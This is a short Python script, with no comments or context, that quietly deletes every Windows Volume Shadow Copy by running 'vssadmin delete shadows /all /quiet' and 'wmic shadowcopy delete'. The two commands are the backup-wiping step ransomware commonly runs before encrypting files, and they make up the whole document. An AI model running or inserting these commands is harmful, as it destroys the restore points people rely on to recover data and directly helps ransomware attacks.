import subprocess

subprocess.run(["vssadmin", "delete", "shadows", "/all", "/quiet"])
subprocess.run(["wmic", "shadowcopy", "delete"])
